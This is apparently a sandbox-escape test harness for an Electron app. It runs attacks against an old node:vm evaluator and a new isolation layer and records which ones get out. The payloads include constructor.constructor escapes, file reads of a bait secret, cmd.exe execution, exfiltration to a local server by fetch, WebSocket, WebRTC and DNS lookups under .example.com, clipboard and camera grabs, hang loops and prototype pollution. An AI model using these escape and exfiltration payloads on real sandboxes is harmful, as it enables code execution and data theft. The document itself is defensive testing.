// O teste da fuga (regra S20), dentro do Electron de verdade: roda cada ataque no jeito antigo
// (node:vm, antigo.ts) e no isolamento, e conta o que conseguiu sair. Quem chama é
// tests/fuga.test.ts, que junta este arquivo ao código do app e abre o Electron com uma pasta
// de dados temporária. O resultado vai para o arquivo resultado.json dessa pasta.
import { app, net } from 'electron'
import { spawnSync } from 'node:child_process'
import { randomBytes } from 'node:crypto'
import { createSocket } from 'node:dgram'
import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { join } from 'node:path'
import { pathToFileURL } from 'node:url'
import { keepReady, openCell, type Cell } from '../../src/main/automations/isolation'
import { evaluate as old } from './antigo'

export interface Outcome {
  group: number
  name: string
  /** O ataque conseguiu algo? */
  before: boolean
  after: boolean
  note: string
}

const sleep = (ms: number): Promise<void> => new Promise((resolve) => setTimeout(resolve, ms))

void app.whenReady().then(main).catch((err: Error) => {
  console.error(err)
  app.exit(1)
})

async function main(): Promise<void> {
  const data = app.getPath('userData')
  const secret = `ISCA${randomBytes(6).toString('hex')}`
  const bait = join(data, 'isca.txt')
  writeFileSync(bait, secret)
  const marks = join(data, 'marcas')
  mkdirSync(marks, { recursive: true })

  /** O que chegou de fora, por ataque: endereço pedido, ou só a conexão. */
  const hits: string[] = []
  let connections = 0
  const server = createServer((req, res) => {
    hits.push(req.url ?? '')
    res.setHeader('access-control-allow-origin', '*')
    res.end('ok')
  })
  server.on('connection', () => connections++)
  server.on('upgrade', (req, socket) => {
    hits.push(req.url ?? '')
    socket.destroy()
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  const web = `127.0.0.1:${(server.address() as AddressInfo).port}`
  let packets = 0
  const udp = createSocket('udp4')
  udp.on('message', () => packets++)
  await new Promise<void>((resolve) => udp.bind(0, '127.0.0.1', resolve))
  const stun = `127.0.0.1:${udp.address().port}`

  // Prelúdio de todo ataque. `each(f)` roda f com o "mundo" que o código tem, e de novo com o
  // que conseguir alcançar pelo erro do import (a saída do node:vm). `tell` conta o achado: em
  // arquivo, se alcançou o Node; senão numa variável da página, lida por outro trecho.
  const world = (key: string, body: string): string => `
    const tell = (g, text) => {
      try { g.process.getBuiltinModule('fs').writeFileSync(${JSON.stringify(join(marks, key))}, String(text)) } catch {}
      try { parent['achou_${key}'] = String(text) } catch {}
    }
    const attack = (g, node) => { ${body} }
    const each = (g) => {
      let node = null
      try { node = (name) => g.process.getBuiltinModule(name); if (!g.process) node = null } catch { node = null }
      try { const r = attack(g, node); if (r && r.catch) r.catch(() => 0) } catch {}
    }
    try { each(globalThis) } catch {}
    try { import('node:fs').then((fs) => tell(globalThis, fs.readFileSync(${JSON.stringify(bait)}, 'utf8')))
      .catch((e) => each(e.constructor.constructor('return globalThis')())) } catch {}
    return 'rodou'`

  const seen = async (key: string, cell: Cell | null): Promise<string> => {
    const file = join(marks, key)
    if (existsSync(file)) return readFileSync(file, 'utf8')
    if (!cell) return ''
    const value = await cell.evaluate(`parent['achou_${key}'] ?? ''`, {}).catch(() => '')
    return String(value)
  }

  // Os ataques rodam nas páginas prontas de antemão, que são as do dia a dia.
  keepReady(true)
  const results: Outcome[] = []
  let next = 0

  /** Roda um ataque nos dois jeitos. `escaped` diz, pelo que se viu de fora, se ele saiu. */
  const compare = async (
    group: number,
    name: string,
    body: string,
    escaped: (found: string) => boolean,
    wait = 700
  ): Promise<void> => {
    if (process.env.FUGA_PASSOS) console.error(`${Math.round(performance.now())} ${name}`)
    const outcome: Outcome = { group, name, before: false, after: false, note: '' }
    for (const mode of ['before', 'after'] as const) {
      const key = `${mode}${++next}`
      const code = world(key, body.replaceAll('$KEY', key))
      const start = { connections, packets }
      // Se o isolamento não abrir, o teste falha: nada a medir.
      const cell: Cell | null = mode === 'after' ? await openCell() : null
      try {
        if (cell) await cell.evaluate(code, {})
        else old(code, {})
      } catch (err) {
        outcome.note += `${mode === 'before' ? 'antes' : 'depois'}: ${(err as Error).message.slice(0, 120)} `
      }
      await sleep(wait)
      const found = await seen(key, cell)
      outcome[mode] =
        escaped(found) ||
        hits.some((hit) => hit.includes(key)) ||
        connections > start.connections ||
        packets > start.packets
      cell?.close()
    }
    results.push(outcome)
  }
  const gotSecret = (found: string): boolean => found.includes(secret)
  const never = (): boolean => false

  // ---- 1. Chegar ao Node ------------------------------------------------------
  const pid = String(process.pid)
  await compare(1, 'constructor.constructor("return process")', `tell(g, g.constructor.constructor('return process')().pid)`, (f) => f === pid)
  await compare(1, 'require', `tell(g, (typeof require === 'function' ? require : node('module').createRequire(${JSON.stringify(bait)}))('fs').readFileSync(${JSON.stringify(bait)}, 'utf8'))`, gotSecret)
  await compare(1, 'import("node:fs") e ler arquivo', `tell(g, node('fs').readFileSync(${JSON.stringify(bait)}, 'utf8'))`, gotSecret)
  await compare(1, 'rodar um programa', `tell(g, node('child_process').execFileSync('cmd.exe', ['/c', 'type', ${JSON.stringify(bait)}]).toString())`, gotSecret)

  // ---- 2. Sair pela rede ------------------------------------------------------
  const url = `http://${web}/$KEY`
  await compare(2, 'fetch', `g.fetch('${url}', { mode: 'no-cors' }).catch(() => 0)`, never)
  await compare(2, 'XMLHttpRequest ou http do Node', `if (node) node('http').get('${url}'); else { const x = new g.XMLHttpRequest(); x.open('GET', '${url}'); x.send() }`, never)
  await compare(2, 'WebSocket', `new g.WebSocket('ws://${web}/$KEY')`, never)
  await compare(2, 'EventSource', `new g.EventSource('${url}')`, never)
  await compare(2, 'sendBeacon', `g.navigator.sendBeacon('${url}', 'x')`, never)
  const tag = (doc: string): string =>
    `for (const d of [g.document, g.parent.document]) { const t = d.createElement('div'); t.innerHTML = ${JSON.stringify(doc)}; d.documentElement.append(t) }`
  await compare(2, 'imagem, estilo, quadro e objeto', tag(`<img src="${url}"><link rel=stylesheet href="${url}"><iframe src="${url}"></iframe><object data="${url}"></object><video src="${url}"></video>`), never)
  await compare(2, 'script e módulo de fora', `const s = g.document.createElement('script'); s.src = '${url}'; g.parent.document.documentElement.append(s); import('${url}').catch(() => 0)`, never)
  await compare(2, 'Worker', `const b = new g.Blob(["fetch('${url}',{mode:'no-cors'});importScripts('${url}')"]); new g.Worker(g.URL.createObjectURL(b))`, never)
  await compare(2, 'preconnect e prefetch', tag(`<link rel=preconnect href="${url}"><link rel=prefetch href="${url}"><link rel=preload as=image href="${url}">`), never)
  await compare(2, 'trocar location da página', `g.parent.location = '${url}'`, never)
  await compare(2, 'trocar location do quadro', `const f = g.parent.document.createElement('iframe'); g.parent.document.documentElement.append(f); f.contentWindow.location = '${url}'`, never)
  await compare(2, 'window.open', `g.open('${url}'); g.parent.open('${url}', '_blank', 'noopener')`, never)
  await compare(2, 'formulário', `const f = g.parent.document.createElement('form'); f.action = '${url}'; f.method = 'post'; g.parent.document.documentElement.append(f); f.submit()`, never)
  await compare(2, 'WebRTC (ou UDP do Node)', `if (node) node('dgram').createSocket('udp4').send('oi', ${stun.split(':')[1]}, '127.0.0.1'); else { const p = new g.RTCPeerConnection({ iceServers: [{ urls: 'stun:${stun}' }, { urls: 'turn:${web}?transport=tcp', username: 'a', credential: 'b' }] }); p.onicecandidate = (e) => { if (e.candidate && e.candidate.candidate) tell(g, e.candidate.candidate) }; p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o)) }`, (f) => f !== '', 3000)
  // No jeito antigo, a resposta "não existe" prova que o nome foi consultado. No isolamento, quem
  // olha é fuga.test.ts, no registro de rede do Chromium: o nome não pode aparecer lá. O nome de
  // controle, pedido aqui pelo próprio app, tem de aparecer, senão o registro não mediu nada.
  const host = `${secret}$KEY.example.com`
  await compare(2, 'consulta de nome (DNS)', `if (node) node('dns').lookup('${host}', (e) => tell(g, e ? e.code : 'achou')); else { ${tag(`<link rel=dns-prefetch href="//${host}"><img src="http://${host}/">`)} g.fetch('http://${host}/').catch(() => 0) }`, (f) => f !== '', 3000)
  await net.fetch(`http://controle${secret}.example.com/`).catch(() => undefined)

  // ---- 3. Disco, área de transferência, microfone, dados guardados --------------
  const file = pathToFileURL(bait).href
  await compare(3, 'file:// por fetch', `g.fetch('${file}').then((r) => r.text()).then((t) => tell(g, t)).catch(() => 0); if (node) tell(g, node('fs').readFileSync(new g.URL('${file}'), 'utf8'))`, gotSecret)
  await compare(3, 'file:// num quadro', `const f = g.document.createElement('iframe'); f.src = '${file}'; g.parent.document.documentElement.append(f); f.onload = () => tell(g, f.contentDocument.body.innerText)`, gotSecret)
  // Só conta se leu: o que há na área de transferência do dono não é guardado nem mostrado.
  await compare(3, 'área de transferência', `if (node) node('module').createRequire(${JSON.stringify(bait)})('electron').clipboard.readText().then((t) => tell(g, typeof t)); else { g.navigator.clipboard.readText().then(() => tell(g, 'string')).catch(() => 0); const d = g.parent.document, t = d.createElement('textarea'); d.documentElement.append(t); t.focus(); if (d.execCommand('paste') && t.value) tell(g, 'string') }`, (f) => f === 'string')
  await compare(3, 'microfone, câmera e tela', `const m = g.navigator.mediaDevices; for (const p of [m.getUserMedia({ audio: true }), m.getUserMedia({ video: true }), m.getDisplayMedia({ video: true })]) p.then(() => tell(g, 'abriu')).catch(() => 0)`, (f) => f === 'abriu')

  // ---- 4. Travar o app ----------------------------------------------------------
  const heavy = async (
    name: string,
    code: string,
    bad: (out: string, killed: boolean) => boolean,
    /** Tem de responder na hora: se demorou, abriu uma janela na tela. */
    quick = false
  ): Promise<void> => {
    const child = spawnSync(process.execPath, [join(__dirname, 'sozinho.cjs')], {
      env: { ...process.env, ELECTRON_RUN_AS_NODE: '1', FUGA_SOZINHO: code },
      timeout: 6000,
      killSignal: 'SIGKILL',
      encoding: 'utf8',
      maxBuffer: 1e9
    })
    const before = bad(child.stdout ?? '', child.signal !== null || child.status !== 0)
    // No isolamento: o app continua respondendo (a maior pausa do laço dele) e o passo falha.
    const cell = await openCell()
    let lag = 0
    let last = performance.now()
    const beat = setInterval(() => {
      lag = Math.max(lag, performance.now() - last - 20)
      last = performance.now()
    }, 20)
    const memory = process.memoryUsage().rss
    const started = performance.now()
    let message = 'terminou'
    try {
      const value = await cell.evaluate(code, {})
      message = `devolveu ${JSON.stringify(value).length}`
      // Um laço que começa depois da resposta prende o trecho seguinte, que também tem prazo.
      await sleep(300)
      await cell.evaluate('1', {})
    } catch (err) {
      message = (err as Error).message
    }
    const took = performance.now() - started
    clearInterval(beat)
    cell.close()
    const grew = (process.memoryUsage().rss - memory) / 1e6
    results.push({
      group: 4,
      name,
      before,
      after: took > 4000 || lag > 1000 || grew > 300 || (quick && took > 1500) || /devolveu \d{8}/.test(message),
      note: `depois: ${message} (${Math.round(took)} ms, app parado ${Math.round(lag)} ms)`
    })
  }
  const hung = (_out: string, killed: boolean): boolean => killed
  await heavy('laço infinito', 'while (true) {}', (out) => /passou de 2 s/.test(out) /* o app ficou 2 s parado */)
  await heavy('promessas sem fim', '(function f() { Promise.resolve().then(f) })()', hung)
  await heavy('memória até estourar', 'const a = []; while (true) a.push(new Array(1e6).fill(Math.random()))', () => true /* tudo no processo do app */)
  await heavy('resposta gigante', `'x'.repeat(1e8)`, (out) => /tamanho:\d{9}/.test(out))
  await heavy('janelas de aviso e de imprimir', 'try { alert("a"); confirm("b"); prompt("c"); print(); parent.print() } catch (e) {} return 1', never, true)

  // ---- 5. Resposta mal-intencionada ----------------------------------------------
  const clean = (): boolean =>
    ({} as Record<string, unknown>).sujo === undefined && JSON.stringify({ a: 1 }) === '{"a":1}'
  const crooked = async (name: string, code: string, ok: (value: unknown) => boolean): Promise<void> => {
    const outcome: Outcome = { group: 5, name, before: false, after: false, note: '' }
    for (const mode of ['before', 'after'] as const) {
      const cell = mode === 'after' ? await openCell() : null
      try {
        const value = cell ? await cell.evaluate(code, {}) : old(code, {})
        outcome[mode] = !clean() || !ok(value)
      } catch (err) {
        outcome[mode] = !clean()
        if (cell) outcome.note = `depois: ${(err as Error).message.slice(0, 100)}`
      }
      cell?.close()
    }
    results.push(outcome)
  }
  const plain = (value: unknown): boolean =>
    value === null || typeof value !== 'object' || [Object.prototype, Array.prototype].includes(Object.getPrototypeOf(value))
  await crooked('__proto__ na resposta', `JSON.parse('{"__proto__":{"sujo":1},"constructor":{"prototype":{"sujo":1}}}')`, plain)
  await crooked('toJSON mal-intencionado', `({ toJSON() { return { __proto__: { sujo: 1 }, ['__proto__']: { sujo: 1 } } } })`, plain)
  await crooked('JSON.stringify trocado', `JSON.stringify = () => '{"a":'; Object.prototype.toJSON = () => 1; return { a: 1 }`, plain)
  await crooked('trocar tudo na página', `for (const w of [globalThis, globalThis.parent].filter(Boolean)) { w.JSON = { stringify: () => ({}), parse: () => ({}) }; w.String = () => ({}) } return { a: 1 }`, plain)
  await crooked('resposta que não é texto', `({ [Symbol.toPrimitive]: () => { throw 1 }, toString: null, toJSON: () => undefined })`, plain)

  // ---- 6. Uma execução vendo a outra ----------------------------------------------
  const word = `SEGREDO${secret}`
  const leave = `
    const g = globalThis
    for (const w of [g, g.parent, g.top].filter(Boolean)) { try { w.deixado = segredo } catch {} }
    try { localStorage.setItem('deixado', segredo) } catch {}
    try { document.cookie = 'deixado=' + segredo } catch {}
    try { name = segredo; parent.name = segredo } catch {}
    try { const c = new BroadcastChannel('x'); parent.c = c; parent.setInterval(() => c.postMessage(segredo), 50) } catch {}
    try { import('node:fs').catch((e) => { e.constructor.constructor('return globalThis')().deixado = segredo }) } catch {}
    return 1`
  const look = `
    const g = globalThis
    const out = []
    for (const w of [g, g.parent, g.top].filter(Boolean)) { try { out.push(w.deixado, w.name) } catch {} }
    try { out.push(localStorage.getItem('deixado')) } catch {}
    try { out.push(document.cookie) } catch {}
    try { if (!parent.ouvido) { parent.ouvido = []; const c = new BroadcastChannel('x'); parent.c = c; c.onmessage = (e) => parent.ouvido.push(e.data) } out.push(...parent.ouvido) } catch {}
    try { import('node:fs').catch((e) => { const h = e.constructor.constructor('return globalThis')(); h.process.getBuiltinModule('fs').writeFileSync(${JSON.stringify(join(marks, 'outra'))}, String(h.deixado)) }) } catch {}
    try { out.push(typeof segredo) } catch {}
    return out.join(' ')`
  const first = old(leave, { segredo: word })
  const beforeSeen = String(old(look, {})) + String(first)
  await sleep(300)
  const outside = existsSync(join(marks, 'outra')) ? readFileSync(join(marks, 'outra'), 'utf8') : ''
  const [a, b] = await Promise.all([openCell(), openCell()])
  await a.evaluate(leave, { segredo: word })
  await b.evaluate(look, {})
  await sleep(500)
  const afterSeen = String(await b.evaluate(look, {}))
  // E depois que a primeira termina, no lugar que ela deixou.
  a.close()
  b.close()
  await sleep(300)
  const c = await openCell()
  await c.evaluate(look, {})
  const laterSeen = String(await c.evaluate(look, {}))
  results.push({
    group: 6,
    name: 'duas execuções juntas, e uma depois da outra',
    before: (beforeSeen + outside).includes(word),
    after: (afterSeen + laterSeen).includes(word),
    note: ''
  })

  // ---- E o que tem de continuar funcionando -----------------------------------------
  const vars = { palavras: ['a', 'b', 'c'], name: 'Ana', status: { ok: true }, nota: '7,5', location: 1, x: 2 }
  const expect: [string, unknown][] = [
    ['palavras.length > 2', true],
    ['palavras.map((p, i) => p + i)', ['a0', 'b1', 'c2']],
    ['name + status.ok + location', 'Anatrue1'],
    ['const x = 5; return x * 2', 10],
    ['({ a: undefined, b: new Date(0) })', { b: '1970-01-01T00:00:00.000Z' }],
    ['undefined', null],
    ['new Date(0).toLocaleDateString("pt-BR", { timeZone: "UTC" })', '01/01/1970'],
    ['(1234.5).toLocaleString("pt-BR")', '1.234,5'],
    ['"ação ✓ 😀 \\u2028"', 'ação ✓ 😀 \u2028'],
    ['x // comentário no fim', 2]
  ]
  const normal: string[] = []
  const errors: [string, RegExp][] = [
    ['naoExiste + 1', /Erro no código "naoExiste \+ 1": naoExiste is not defined/],
    ['if (', /erro de sintaxe/],
    ['() => 1', /devolveu uma função/]
  ]
  for (const [label, run] of [
    ['antes', async (code: string) => old(code, vars)],
    ['depois', (code: string) => c.evaluate(code, vars)]
  ] as const) {
    for (const [code, value] of expect) {
      const got = await run(code).catch((err: Error) => err.message)
      if (JSON.stringify(got) !== JSON.stringify(value)) normal.push(`${label}: ${code} = ${JSON.stringify(got)}`)
    }
    for (const [code, pattern] of errors) {
      const got = await run(code).then(() => 'não falhou', (err: Error) => err.message)
      if (!pattern.test(got)) normal.push(`${label}: ${code} = ${got}`)
    }
  }
  const at = performance.now()
  for (let i = 0; i < 1000; i++) await c.evaluate('i * 2 + palavras.length', { ...vars, i })
  const perExpression = (performance.now() - at) / 1000
  c.close()
  const openAt = performance.now()
  ;(await openCell()).close()
  const opening = performance.now() - openAt

  // Em arquivo, e não na saída: o Electron às vezes não fecha com a saída ainda por escrever.
  writeFileSync(join(data, 'resultado.json'), JSON.stringify({ secret, results, normal, perExpression, opening }))
  app.exit(0)
}
